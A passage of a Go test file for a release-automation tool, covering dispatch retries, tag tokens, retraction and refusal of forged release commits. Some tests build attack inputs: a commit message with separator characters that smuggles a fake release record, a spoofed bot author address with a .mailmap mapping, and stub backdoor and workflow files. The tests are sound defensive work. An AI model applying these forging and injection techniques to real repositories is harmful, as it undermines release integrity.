				t.Errorf("make_latest per write = %v, want %v", latest, tc.wantLatest)
			}
		})
	}
}

// TestADispatchThatFailedPartlyIsFinishedOnce: a dispatch that fails for one
// target still dispatches the others and leaves the release pending; the
// next reconcile dispatches only the missing one and marks it done; after
// that no run listing is ever read again (S1-M2).
func TestADispatchThatFailedPartlyIsFinishedOnce(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	w.prepare("1.1.0", punctuated, nil)
	w.gh.fail["dispatches/release-images.yml"] = 1
	err := publishMain(w, f, collectCut(t, w, f))
	if err == nil || !strings.Contains(err.Error(), "1 of 6 dispatches for v1.1.0 failed") {
		t.Fatalf("publish error = %v, want the one failed target named", err)
	}
	if len(w.gh.dispatched) != 5 || refAt(w, doneRef("1.1.0")) != "" || refAt(w, pendingRef("1.1.0")) == "" {
		t.Fatalf("dispatched %v, done %q, pending %q", w.gh.dispatched, refAt(w, doneRef("1.1.0")), refAt(w, pendingRef("1.1.0")))
	}
	if err := f.reconcile(context.Background(), io.Discard); err != nil {
		t.Fatalf("reconcile: %v\n%s", err, log)
	}
	if len(w.gh.dispatched) != 6 || w.gh.dispatched[5] != "release-images.yml@v1.1.0" {
		t.Errorf("dispatched %v, want only release-images.yml added", w.gh.dispatched)
	}
	runsBefore := w.gh.count("GET", "actions/workflows/")
	if err := f.reconcile(context.Background(), io.Discard); err != nil {
		t.Fatal(err)
	}
	if n := w.gh.count("GET", "actions/workflows/") - runsBefore; n != 0 || len(w.gh.dispatched) != 6 {
		t.Errorf("a reconcile over a done release read %d run listings and dispatched %v", n, w.gh.dispatched)
	}
}

// TestAnEarlierReleasesRunIsNotThisOnes: "already dispatched" needs a run on
// this release's commit, even from a listing that does not filter (S2-L5).
func TestAnEarlierReleasesRunIsNotThisOnes(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	w.gh.runsUnfiltered = true
	w.gh.runs["docs.yml"] = []workflowRun{{ID: 1, Event: "workflow_dispatch", HeadBranch: "main", HeadSHA: w.firstSHA}}
	w.prepare("1.1.0", punctuated, nil)
	if err := publishMain(w, f, collectCut(t, w, f)); err != nil {
		t.Fatalf("publish: %v\n%s", err, log)
	}
	if !slices.ContainsFunc(w.gh.dispatched, func(d string) bool { return strings.HasPrefix(d, "docs.yml@main") }) {
		t.Errorf("docs.yml was not dispatched: %v", w.gh.dispatched)
	}
}

// TestOnlyTheDocsDispatchOutlivesAMovedBranch (F13): once a merge landed
// after the release commit, a branch dispatch runs the tip. A target that
// is a signal about the release commit — image.yml builds it (source_sha),
// 🧪 Tests tests it — is not dispatched, with a notice; docs.yml, which
// builds the tip when it holds the release (release_sha), is, with the
// inputs the tip's definition declares.
//
// Mutations seen red: docs.yml skipped once the branch moved; 🧪 Tests
// dispatched once it moved; release_sha not sent.
func TestOnlyTheDocsDispatchOutlivesAMovedBranch(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	w.prepare("1.1.0", punctuated, nil)
	rc := pendingCommit(t, w, f)
	for _, stage := range []func(context.Context, releaseCommit) error{f.tagRelease, f.publishRelease} {
		if err := stage(context.Background(), rc); err != nil {
			t.Fatal(err)
		}
	}
	landOnMain(t, w, "fix: merged after the release", nil)
	if err := f.dispatch(context.Background(), rc); err != nil {
		t.Fatal(err)
	}
	want := []string{"docs.yml@main map[release_sha:" + rc.SHA + "]", "image.yml@v1.1.0", "release-images.yml@v1.1.0", "release.yml@v1.1.0"}
	if got := slices.Sorted(slices.Values(w.gh.dispatched)); !slices.Equal(got, want) {
		t.Errorf("dispatched %v, want %v", got, want)
	}
	for _, target := range []string{"image.yml@main", "tests.yml@main"} {
		if !strings.Contains(log.String(), "::notice::"+target+" not dispatched: it runs on the release commit "+rc.SHA+", and main moved to") {
			t.Errorf("no notice for the moot %s:\n%s", target, log)
		}
	}
}

// TestAPendingReleaseDispatchesEachTargetOnce (P1): while a release stays
// pending (one tag dispatch keeps failing), every reconcile retries the
// dispatches, and each branch target is dispatched at most once — on an
// unmoved branch and on one a merge moved past the release. A dispatched
// 🧪 Tests run, whose completion starts version.yml again, is never
// dispatched twice.
//
// Mutation seen red: the contained target's run lookup matched on the
// release commit's head alone.
func TestAPendingReleaseDispatchesEachTargetOnce(t *testing.T) {
	for _, tc := range []struct {
		name  string
		moved bool
		want  map[string]int
	}{
		{"main not moved", false, map[string]int{"docs.yml@main": 1, "image.yml@main": 1, "tests.yml@main": 1}},
		{"main moved", true, map[string]int{"docs.yml@main": 1, "image.yml@main": 0, "tests.yml@main": 0}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, log := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			pendingCommit(t, w, f)
			if tc.moved {
				landOnMain(t, w, "fix: merged after the release", nil)
			}
			w.gh.fail["dispatches/release-images.yml"] = 1000
			for range 3 {
				if err := f.reconcile(context.Background(), io.Discard); err == nil {
					t.Fatalf("reconcile finished a release whose dispatch keeps failing\n%s", log)
				}
			}
			for target, want := range tc.want {
				n := 0
				for _, d := range w.gh.dispatched {
					if d == target || strings.HasPrefix(d, target+" ") {
						n++
					}
				}
				if n != want {
					t.Errorf("%s dispatched %d times over three reconciles, want %d: %v", target, n, want, w.gh.dispatched)
				}
			}
		})
	}
}

// TestOnlyALiveDocsRunHoldsTheRelease: on a moved branch, a docs.yml run
// already dispatched after the release commit on a tip that holds it
// stands in for the release's own only while it is queued, in progress or
// concluded success; a cancelled manual run does not, and the flow
// dispatches. A first page of 100 runs all newer than the release commit is
// scanned for one that holds the release, and the flow dispatches when none
// does; a run whose head cannot be fetched is passed over. A branch
// rewritten without the release commit is an error: the dispatch is retried.
//
// Mutations seen red: the run's state ignored; a full page refused; an
// unfetchable head fatal; the rewritten branch a notice.
func TestOnlyALiveDocsRunHoldsTheRelease(t *testing.T) {
	setup := func(t *testing.T) (*world, *flow, *bytes.Buffer, releaseCommit, string) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		w.prepare("1.1.0", punctuated, nil)
		rc := pendingCommit(t, w, f)
		for _, stage := range []func(context.Context, releaseCommit) error{f.tagRelease, f.publishRelease} {
			if err := stage(context.Background(), rc); err != nil {
				t.Fatal(err)
			}
		}
		return w, f, log, rc, landOnMain(t, w, "fix: merged after the release", nil)
	}
	docsDispatches := func(w *world) int {
		n := 0
		for _, d := range w.gh.dispatched {
			if strings.HasPrefix(d, "docs.yml@main") {
				n++
			}
		}
		return n
	}
	for _, tc := range []struct {
		status, conclusion string
		want               int
	}{
		{"completed", "cancelled", 1},
		{"completed", "failure", 1},
		{"in_progress", "", 0},
		{"completed", "success", 0},
	} {
		t.Run("a manual run "+tc.status+" "+tc.conclusion, func(t *testing.T) {
			w, f, log, rc, tip := setup(t)
			created := time.Now()
			w.gh.runs["docs.yml"] = append(w.gh.runs["docs.yml"], workflowRun{ID: 900, Event: "workflow_dispatch", HeadBranch: "main", HeadSHA: tip, CreatedAt: &created, Status: tc.status, Conclusion: tc.conclusion})
			if err := f.dispatch(context.Background(), rc); err != nil {
				t.Fatalf("dispatch: %v\n%s", err, log)
			}
			if got := docsDispatches(w); got != tc.want {
				t.Errorf("docs.yml dispatched %d times beside a %s/%s manual run, want %d: %v", got, tc.status, tc.conclusion, tc.want, w.gh.dispatched)
			}
		})
	}
	t.Run("a branch rewritten without the release commit", func(t *testing.T) {
		w, f, log, rc, _ := setup(t)
		gittest.Run(t, w.origin, "update-ref", "refs/heads/main", rc.Parent)
		err := f.dispatch(context.Background(), rc)
		if err == nil || !strings.Contains(err.Error(), "which does not contain the release commit "+rc.SHA) || docsDispatches(w) != 0 {
			t.Errorf("dispatch on a rewritten branch = %v, docs dispatched %d times\n%s", err, docsDispatches(w), log)
		}
	})
	for _, holder := range []bool{false, true} {
		t.Run(fmt.Sprintf("a first page of runs all newer than the release commit, the newest holding it: %v", holder), func(t *testing.T) {
			w, f, log, rc, tip := setup(t)
			for i := range 101 {
				created := time.Now()
				head := rc.Parent
				if holder && i == 100 {
					head = tip
				}
				w.gh.runs["docs.yml"] = append(w.gh.runs["docs.yml"], workflowRun{ID: int64(1000 + i), Event: "workflow_dispatch", HeadBranch: "main", HeadSHA: head, CreatedAt: &created, Status: "completed", Conclusion: "success"})
			}
			want := 1
			if holder {
				want = 0
			}
			if err := f.dispatch(context.Background(), rc); err != nil || docsDispatches(w) != want {
				t.Errorf("dispatch over 101 newer runs = %v, docs dispatched %d times, want %d\n%s", err, docsDispatches(w), want, log)
			}
		})
	}
	t.Run("a run whose head cannot be fetched", func(t *testing.T) {
		w, f, log, rc, _ := setup(t)
		created := time.Now()
		w.gh.runs["docs.yml"] = append(w.gh.runs["docs.yml"], workflowRun{ID: 900, Event: "workflow_dispatch", HeadBranch: "main", HeadSHA: strings.Repeat("e", 40), CreatedAt: &created, Status: "completed", Conclusion: "success"})
		if err := f.dispatch(context.Background(), rc); err != nil || docsDispatches(w) != 1 {
			t.Errorf("dispatch beside an unfetchable run = %v, docs dispatched %d times, want 1\n%s", err, docsDispatches(w), log)
		}
	})
}

// TestADocsDispatchRunsTheTipsDefinition (P2): a dispatch on a moved branch
// runs the tip's docs.yml, which a later merge may have changed. The inputs
// sent are those the tip declares — a renamed input is not sent, and the
// release finishes rather than fail with a 422 on every reconcile — and a
// tip whose docs.yml takes no dispatch is skipped with a notice.
//
// Mutation seen red: the release commit's inputs sent as they are.
func TestADocsDispatchRunsTheTipsDefinition(t *testing.T) {
	src, err := os.ReadFile(filepath.Join(repoRoot, ".github/workflows/docs.yml"))
	if err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		name, from, to, want, notice string
	}{
		{"the input renamed", "      release_sha:\n", "      release_commit:\n", "docs.yml@main", ""},
		{"no dispatch trigger", "  workflow_dispatch:\n", "  repository_dispatch:\n", "", "takes no workflow_dispatch"},
		{"a required input with no default", "      release_sha:\n", "      site_root:\n        required: true\n      release_sha:\n", "", "requires the input site_root"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, log := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			pendingCommit(t, w, f)
			edited := strings.Replace(string(src), tc.from, tc.to, 1)
			if edited == string(src) {
				t.Fatalf("docs.yml has no %q", tc.from)
			}
			landOnMain(t, w, "ci(docs): edit the dispatch", map[string]string{".github/workflows/docs.yml": edited})
			if err := f.reconcile(context.Background(), io.Discard); err != nil || refAt(w, doneRef("1.1.0")) == "" {
				t.Fatalf("reconcile = %v\n%s", err, log)
			}
			var docs []string
			for _, d := range w.gh.dispatched {
				if strings.HasPrefix(d, "docs.yml@") {
					docs = append(docs, d)
				}
			}
			if want := []string{tc.want}; (tc.want == "" && len(docs) != 0) || (tc.want != "" && !slices.Equal(docs, want)) {
				t.Errorf("docs dispatches %v, want %q", docs, tc.want)
			}
			if tc.notice != "" && !strings.Contains(log.String(), tc.notice) {
				t.Errorf("no notice %q:\n%s", tc.notice, log)
			}
		})
	}
}

// TestTheReleaseTagIsWrittenWithTheReleaseAppsToken: on a release commit
// GitHub signed, the tag's ref is created with the release app's token, never
// a job's own (#4427); the reconcile job, which holds no such token,
// defers a pending release whose tag is missing — it writes nothing past the
// tag, never tries the job token, and names the tag on stdout — and the
// reconcile-tag job, with the token, finishes it.
func TestTheReleaseTagIsWrittenWithTheReleaseAppsToken(t *testing.T) {
	t.Run("publish", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		w.prepare("1.1.0", punctuated, nil)
		dir := collectCut(t, w, f)
		if err := w.publish(f, dir, "main", "workflow_dispatch", "minor", "", w.baseSHA); err != nil {
			t.Fatalf("publish: %v\n%s", err, log)
		}
		if refAt(w, "tags/v1.1.0") == "" || w.gh.jobTokenTags != 0 {
			t.Errorf("tag %q, job token tag attempts %d: want the tag, written with the app's token alone\n%s", refAt(w, "tags/v1.1.0"), w.gh.jobTokenTags, log)
		}
	})
	t.Run("reconcile, then reconcile-tag", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		w.prepare("1.1.0", punctuated, nil)
		pendingCommit(t, w, f)
		app := f.committer
		f.committer = nil
		var out bytes.Buffer
		if err := f.reconcile(context.Background(), &out); err != nil {
			t.Fatalf("reconcile without the app's token: %v\n%s", err, log)
		}
		if out.String() != "tags=v1.1.0\nwaiting=\n" {
			t.Errorf("reconcile printed %q, want the deferred tag", out.String())
		}
		if refAt(w, "tags/v1.1.0") != "" || w.gh.jobTokenTags != 0 || len(w.gh.dispatched) != 0 || refAt(w, doneRef("1.1.0")) != "" || refAt(w, pendingRef("1.1.0")) == "" {
			t.Fatalf("the deferring reconcile wrote past the tag: tag %q, job token tag attempts %d, dispatched %v, done %q, pending %q", refAt(w, "tags/v1.1.0"), w.gh.jobTokenTags, w.gh.dispatched, refAt(w, doneRef("1.1.0")), refAt(w, pendingRef("1.1.0")))
		}
		f.committer = app
		out.Reset()
		if err := f.reconcile(context.Background(), &out); err != nil {
			t.Fatalf("reconcile with the app's token: %v\n%s", err, log)
		}
		if out.String() != "tags=\nwaiting=\n" || refAt(w, "tags/v1.1.0") == "" || refAt(w, doneRef("1.1.0")) == "" || refAt(w, pendingRef("1.1.0")) != "" {
			t.Errorf("reconcile-tag printed %q, tag %q, done %q, pending %q: want the release finished", out.String(), refAt(w, "tags/v1.1.0"), refAt(w, doneRef("1.1.0")), refAt(w, pendingRef("1.1.0")))
		}
	})
	t.Run("an already tagged pending release needs no token", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		w.prepare("1.1.0", punctuated, nil)
		rc := pendingCommit(t, w, f)
		if err := f.tagRelease(context.Background(), rc); err != nil {
			t.Fatal(err)
		}
		f.committer = nil
		var out bytes.Buffer
		if err := f.reconcile(context.Background(), &out); err != nil {
			t.Fatalf("reconcile: %v\n%s", err, log)
		}
		if out.String() != "tags=\nwaiting=\n" || refAt(w, doneRef("1.1.0")) == "" {
			t.Errorf("printed %q, done %q: a tagged release finishes without the app's token", out.String(), refAt(w, doneRef("1.1.0")))
		}
	})
}

// TestReconcileFinishesAPendingRelease: whatever stage a run stopped at, the
// next reconcile finishes the release from its pending marker, also once
// ordinary commits buried it (F1, F2), and also when it landed on the
// release line rather than main (M1, probe P4).
func TestReconcileFinishesAPendingRelease(t *testing.T) {
	complete := []string{"docs.yml@main", "image.yml@main", "image.yml@v1.1.0", "release-images.yml@v1.1.0", "release.yml@v1.1.0", "tests.yml@main"}
	for _, tc := range []struct {
		name         string
		stop         func(t *testing.T, w *world, f *flow, rc releaseCommit)
		buried       bool
		wantDispatch []string
	}{
		{name: "commit written, tag object refused", wantDispatch: complete},
		{name: "commit written, then buried by a merge", buried: true, wantDispatch: []string{"docs.yml@main", "image.yml@v1.1.0", "release-images.yml@v1.1.0", "release.yml@v1.1.0"}},
		{name: "tagged, no Release", stop: func(t *testing.T, w *world, f *flow, rc releaseCommit) {
			if err := f.tagRelease(context.Background(), rc); err != nil {
				t.Fatal(err)
			}
		}, wantDispatch: complete},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, log := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			rc := pendingCommit(t, w, f)
			if tc.stop != nil {
				tc.stop(t, w, f, rc)
			}
			if tc.buried {
				landOnMain(t, w, "fix: merged after the release", nil)
			}
			if err := f.reconcile(context.Background(), io.Discard); err != nil {
				t.Fatalf("reconcile: %v\n%s", err, log)
			}
			var got []string
			for _, d := range w.gh.dispatched {
				d, _, _ = strings.Cut(d, " ")
				got = append(got, d)
			}
			slices.Sort(got)
			if !slices.Equal(got, tc.wantDispatch) {
				t.Errorf("dispatched %v, want %v", got, tc.wantDispatch)
			}
			if refAt(w, doneRef("1.1.0")) == "" || refAt(w, pendingRef("1.1.0")) != "" {
				t.Errorf("done %q pending %q after reconcile", refAt(w, doneRef("1.1.0")), refAt(w, pendingRef("1.1.0")))
			}
		})
	}
	t.Run("a line release found from any run", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		gittest.Run(t, w.origin, "update-ref", "refs/heads/release/v1", w.baseSHA)
		gittest.Run(t, w.work, "fetch", "-q", "origin")
		gittest.Run(t, w.work, "checkout", "-q", "-B", "release/v1", "origin/release/v1")
		w.prepare("1.1.0", punctuated, nil)
		dir := collectCut(t, w, f)
		w.gh.fail["dispatches/release.yml"] = 1
		if err := w.publish(f, dir, "release/v1", "workflow_dispatch", "minor", "", w.baseSHA); err == nil {
			t.Fatal("the injected dispatch failure did not fail")
		}
		landOnMain(t, w, "feat!: the breaking change", nil)
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatalf("reconcile: %v\n%s", err, log)
		}
		if refAt(w, doneRef("1.1.0")) == "" || refAt(w, pendingRef("1.1.0")) != "" {
			t.Errorf("the line release was not finished: done %q pending %q\n%s", refAt(w, doneRef("1.1.0")), refAt(w, pendingRef("1.1.0")), log)
		}
	})
}

// TestADoneReleaseIsNeverTouchedAgain: an operator's retraction (the
// Release and the v-tag deleted, the done marker kept) stays retracted, and
// a tag pushed again by hand on its commit publishes nothing (S1-H3, L2).
func TestADoneReleaseIsNeverTouchedAgain(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	w.prepare("1.1.0", punctuated, nil)
	if err := publishMain(w, f, collectCut(t, w, f)); err != nil {
		t.Fatalf("publish: %v\n%s", err, log)
	}
	sha := w.originRef("refs/tags/v1.1.0^{commit}")
	tagObject := w.originRef("refs/tags/v1.1.0")
	if err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", sha, &bytes.Buffer{}); err != nil {
		t.Fatalf("verify-tag of the done release: %v", err)
	}
	if err := f.retract(context.Background(), "1.1.0"); err != nil {
		t.Fatal(err)
	}
	delete(w.gh.releases, "v1.1.0")
	gittest.Run(t, w.origin, "tag", "-d", "v1.1.0")
	callsBefore := len(w.gh.calls)
	if err := f.reconcile(context.Background(), io.Discard); err != nil {
		t.Fatal(err)
	}
	for _, c := range w.gh.calls[callsBefore:] {
		if !strings.HasPrefix(c, "GET ") {
			t.Errorf("reconcile wrote over a retracted release: %s", c)
		}
	}
	// The very tag object pushed back: refused, as retracted.
	gittest.Run(t, w.origin, "update-ref", "refs/tags/v1.1.0", tagObject)
	err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", sha, &bytes.Buffer{})
	if err == nil || !strings.Contains(err.Error(), "was retracted") {
		t.Errorf("verify-tag over the retracted release's own tag pushed back: %v", err)
	}
	// Another tag object of the same commit: refused too.
	gittest.Run(t, w.origin, "tag", "-f", "-a", "-m", "Release 1.1.0\n\n"+flowTrailer, "v1.1.0", sha)
	if err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", sha, &bytes.Buffer{}); err == nil || !strings.Contains(err.Error(), "was retracted") {
		t.Errorf("verify-tag over a hand-pushed tag of a retracted release: %v", err)
	}
	// A pending marker put back on its base is never finished.
	gittest.Run(t, w.origin, "update-ref", "refs/"+pendingRef("1.1.0"), w.baseSHA)
	if err := f.reconcile(context.Background(), io.Discard); err == nil || !strings.Contains(err.Error(), "was retracted") {
		t.Errorf("reconcile over a retracted release's pending marker: %v", err)
	}
}

// TestAReleaseCommitIsAdoptedByItsIdentity: findRelease adopts a release
// commit by its author's noreply address, which carries the bot account's
// id — the release app's, or the job token's for the releases written before
// it — and refuses one under the app's NAME with another address. GitHub's
// signature is required on top (TestAForgedReleaseIsNeverAdopted).
func TestAReleaseCommitIsAdoptedByItsIdentity(t *testing.T) {
	full := func(w *world) map[string]string {
		var log bytes.Buffer
		derived, err := w.flow(&log).derive(w.baseSHA, "main", "1.1.0", punctuated)
		if err != nil {
			t.Fatalf("derive: %v\n%s", err, log.String())
		}
		files := map[string]string{}
		for p, b := range derived {
			files[p] = string(b)
		}
		return files
	}
	for _, tc := range []struct {
		name, author, email string
		adopted             bool
	}{
		{"the release app", fakeAppAuthorName, fakeAppAuthorEmail, true},
		{"the job token, before the app", botAuthor, "41898282+github-actions[bot]@users.noreply.github.com", true},
		{"the app's name with another account's address", fakeAppAuthorName, "1+iterion-cloud-release[bot]@users.noreply.github.com", false},
		{"the job token's name with another address", botAuthor, "41898282+github-actions@users.noreply.github.com", false},
		// A .mailmap in the checkout maps this address to the app's; the
		// identity is read raw, so the mapping changes nothing.
		{"an address a .mailmap maps to the app's", "mallory", "mallory@example.com", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, log := mustFlow(t, w)
			w.gh.authorName, w.gh.authorEmail = tc.author, tc.email
			writeTree(t, w.work, map[string]string{".mailmap": fakeAppAuthorName + " <" + fakeAppAuthorEmail + "> mallory <mallory@example.com>\n"})
			sha := forgeRelease(t, w, full(w))
			err := f.reconcile(context.Background(), io.Discard)
			if tc.adopted {
				if err != nil {
					t.Fatalf("reconcile refused the release commit of %s: %v\n%s", tc.name, err, log)
				}
				if got := w.originRef("refs/tags/v1.1.0^{commit}"); got != sha {
					t.Errorf("v1.1.0 is at %q, want the adopted commit %s", got, sha)
				}
				return
			}
			if err == nil || !strings.Contains(err.Error(), "none of") || !strings.Contains(err.Error(), "not adopted") {
				t.Fatalf("reconcile error = %v, want the identity refusal", err)
			}
			if w.originRef("refs/tags/v1.1.0") != "" || len(w.gh.dispatched) > 0 {
				t.Errorf("a release commit under a foreign identity was tagged or dispatched")
			}
		})
	}
}

// TestPublishStopsOnAReleaseCommitUnderAnotherIdentity: a commit GitHub
// wrote under an identity none of releaseAuthors names stops publish right
// after its cut, never announced as waiting to land, the pending marker
// left for an operator: every later reader would refuse it.
func TestPublishStopsOnAReleaseCommitUnderAnotherIdentity(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	w.gh.authorEmail = "iterion-cloud-release[bot]@users.noreply.github.com"
	w.prepare("1.1.0", punctuated, nil)
	err := publishMain(w, f, collectCut(t, w, f))
	if err == nil || !strings.Contains(err.Error(), "none of") || !strings.Contains(err.Error(), "pending marker stays") {
		t.Fatalf("publish error = %v, want the identity refusal\n%s", err, log)
	}
	if w.originRef("refs/tags/v1.1.0") != "" || len(w.gh.dispatched) > 0 || len(w.gh.writes) > 0 {
		t.Errorf("a release commit under a foreign identity was tagged, released or dispatched")
	}
	if refAt(w, pendingRef("1.1.0")) == "" {
		t.Errorf("the pending marker is gone: nothing records the half-written release")
	}
}

// TestPublishWritesNothingWithoutTheReleaseAppsToken: with no committer the
// release is refused before its pending marker, so no half-written release
// waits for a reconcile that cannot write the commit either.
func TestPublishWritesNothingWithoutTheReleaseAppsToken(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	f.committer = nil
	w.prepare("1.1.0", punctuated, nil)
	dir := collectCut(t, w, f)
	before := len(w.gh.calls)
	err := publishMain(w, f, dir)
	if err == nil || !strings.Contains(err.Error(), "RELEASE_COMMIT_TOKEN") {
		t.Fatalf("publish error = %v, want the missing release app token named\n%s", err, log)
	}
	for _, c := range w.gh.calls[before:] {
		if !strings.HasPrefix(c, "GET ") {
			t.Errorf("publish wrote without the release app's token: %s", c)
		}
	}
	if refAt(w, pendingRef("1.1.0")) != "" {
		t.Errorf("publish left a pending marker it can never complete")
	}
}

// forgeRelease writes, the way a second contents: write token could — a
// pending marker on the base and a GitHub-signed bot commit through
// createCommitOnBranch, no pull request — a release commit carrying files,
// naming the live run, which recorded the TRUE derivation of v1.1.0 as its
// intent: what the second token writes is then held to the change that
// intent recorded.
func forgeRelease(t *testing.T, w *world, files map[string]string) string {
	t.Helper()
	recordTrueIntent(t, w, "1.1.0", punctuated)
	return forgeCommit(t, w, files)
}

// forgeCommit writes what forgeRelease's second token writes — the pending
// marker on the base and the GitHub-signed bot commit of v1.1.0 carrying
// files, naming the live run — and records no intent.
func forgeCommit(t *testing.T, w *world, files map[string]string) string {
	t.Helper()
	ctx := context.Background()
	other := w.gh.client()
	if err := other.CreateRef(ctx, "refs/"+pendingRef("1.1.0"), w.baseSHA); err != nil {
		t.Fatal(err)
	}
	var in commitInput
	in.Branch.RepositoryNameWithOwner = fakeRepo
	in.Branch.BranchName = "main"
	in.ExpectedHeadOid = w.baseSHA
	in.Message.Headline = "chore: release v1.1.0"
	in.Message.Body = flowTrailer + "\n" + baseTrailer + w.baseSHA + "\n" + runTrailer + fakeRunID
	in.FileChanges.Additions = []fileAddition{}
	in.FileChanges.Deletions = []fileDeletion{}
	for _, p := range slices.Sorted(keysOf(files)) {
		in.FileChanges.Additions = append(in.FileChanges.Additions, fileAddition{Path: p, Contents: base64.StdEncoding.EncodeToString([]byte(files[p]))})
	}
	sha, err := w.gh.appClient().CreateCommitOnBranch(ctx, in)
	if err != nil {
		t.Fatal(err)
	}
	return sha
}

func keysOf(m map[string]string) func(func(string) bool) {
	return func(yield func(string) bool) {
		for k := range m {
			if !yield(k) {
				return
			}
		}
	}
}

// TestReconcileActsOnMarkersOnly: no commit message is a trust anchor (C1,
// H1, H2), and a marker is not either: under one, a commit is adopted only
// when GitHub signed it, no pull request carries it, and its change is the
// one its run derived and recorded, at an admissible version (P1, H2, probe
// P11). A marker whose
// attempt never landed is deleted; a ref that merely looks like a marker is
// skipped (L1, probes P10, P13).
func TestReconcileActsOnMarkersOnly(t *testing.T) {
	t.Run("forged messages without a marker", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		offBranch := landOnMain(t, w, "feat: a fork head", map[string]string{".github/workflows/pwn.yml": "on: push\n"})
		gittest.Run(t, w.origin, "update-ref", "refs/heads/main", w.baseSHA)
		landOnMain(t, w, "chore: x\n\n\x1e"+offBranch+"\x1fchore: release v9.9.9\n\n"+flowTrailer+"\n"+baseTrailer+w.baseSHA+"\x1e", nil)
		landOnMain(t, w, "docs: the trailer "+flowTrailer+" is quoted here", nil)
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatalf("reconcile: %v\n%s", err, log)
		}
		for _, c := range w.gh.calls {
			if !strings.HasPrefix(c, "GET ") {
				t.Errorf("reconcile wrote with no pending marker: %s", c)
			}
		}
	})
	// full is the faithful release: the derivation itself, plus extra.
	full := func(w *world, extra map[string]string) map[string]string {
		files := map[string]string{}
		var log bytes.Buffer
		derived, err := w.flow(&log).derive(w.baseSHA, "main", "1.1.0", punctuated)
		if err != nil {
			t.Fatalf("derive: %v\n%s", err, log.String())
		}
		for p, b := range derived {
			files[p] = string(b)
		}
		for k, v := range extra {
			files[k] = v
		}
		return files
	}
	for _, tc := range []struct {
		name  string
		files func(w *world) map[string]string
		forge func(w *world, sha string)
		want  string
	}{
		{name: "a second token's release with a backdoor", files: func(w *world) map[string]string {
			return full(w, map[string]string{"cmd/iterion/backdoor.go": "package main\n"})
		}, want: "a release only modifies files in place"},
		{name: "a second token's release with altered floors", files: func(w *world) map[string]string {
			return full(w, map[string]string{"pkg/parser/floors.go": "package parser\n\nconst ContractSince = \"1.1.0\"\n\nfunc init() {}\n"})
		}, want: "is not the commit's"},
		{name: "an unsigned child", files: func(w *world) map[string]string { return full(w, nil) },
			forge: func(w *world, sha string) { w.gh.unsigned[sha] = true }, want: "signed-by-GitHub=false"},
		{name: "a child from a pull request", files: func(w *world) map[string]string { return full(w, nil) },
			forge: func(w *world, sha string) { w.gh.pulls[sha] = 1 }, want: "1 pull request(s): not adopted"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := newWorld(t)
			f, _ := mustFlow(t, w)
			sha := forgeRelease(t, w, tc.files(w))
			if tc.forge != nil {
				tc.forge(w, sha)
			}
			err := f.reconcile(context.Background(), io.Discard)
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("reconcile error = %v, want %q", err, tc.want)
			}
			if w.originRef("refs/tags/v1.1.0") != "" || len(w.gh.dispatched) > 0 {
				t.Errorf("an unproved release was tagged or dispatched")
			}
			if err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", sha, &bytes.Buffer{}); err == nil {
				t.Errorf("verify-tag accepted the forged release")
			}
		})
	}
	t.Run("a second token's faithful release is the derivation, so it is finished", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		forgeRelease(t, w, full(w, nil))
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatalf("reconcile: %v\n%s", err, log)
		}
		if refAt(w, doneRef("1.1.0")) == "" {
			t.Errorf("not finished")
		}
	})
	t.Run("a child that only quotes the trailer never landed", func(t *testing.T) {
		w := newWorld(t)
		f, _ := mustFlow(t, w)
		sha := landOnMain(t, w, "chore: release v1.1.0\n\nIt mentions "+flowTrailer+" inline.\n\n"+baseTrailer+w.baseSHA, nil)
		w.gh.created[sha] = true
		gittest.Run(t, w.origin, "update-ref", "refs/"+pendingRef("1.1.0"), w.baseSHA)
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatalf("reconcile: %v", err)
		}
		if w.originRef("refs/tags/v1.1.0") != "" || refAt(w, pendingRef("1.1.0")) != "" {
			t.Errorf("a quoted trailer was adopted, or the marker stayed")
		}
	})
	t.Run("a merge whose second parent is the base is not its child", func(t *testing.T) {
		w := newWorld(t)
		f, _ := mustFlow(t, w)
		other := filepath.Join(t.TempDir(), "other")
		gittest.Run(t, filepath.Dir(other), "clone", "-q", w.origin, other)
		gittest.Run(t, other, "checkout", "-q", "-b", "side")
		gittest.Run(t, other, "commit", "-q", "--allow-empty", "-m", "side: the marker's base")
		side := gittest.Run(t, other, "rev-parse", "HEAD")
		gittest.Run(t, other, "checkout", "-q", "main")
		tree := gittest.Run(t, other, "write-tree")
		cmd := gittest.Cmd(other, "commit-tree", tree, "-p", "HEAD", "-p", side, "-m", "chore: release v1.1.0\n\n"+flowTrailer+"\n"+baseTrailer+side)
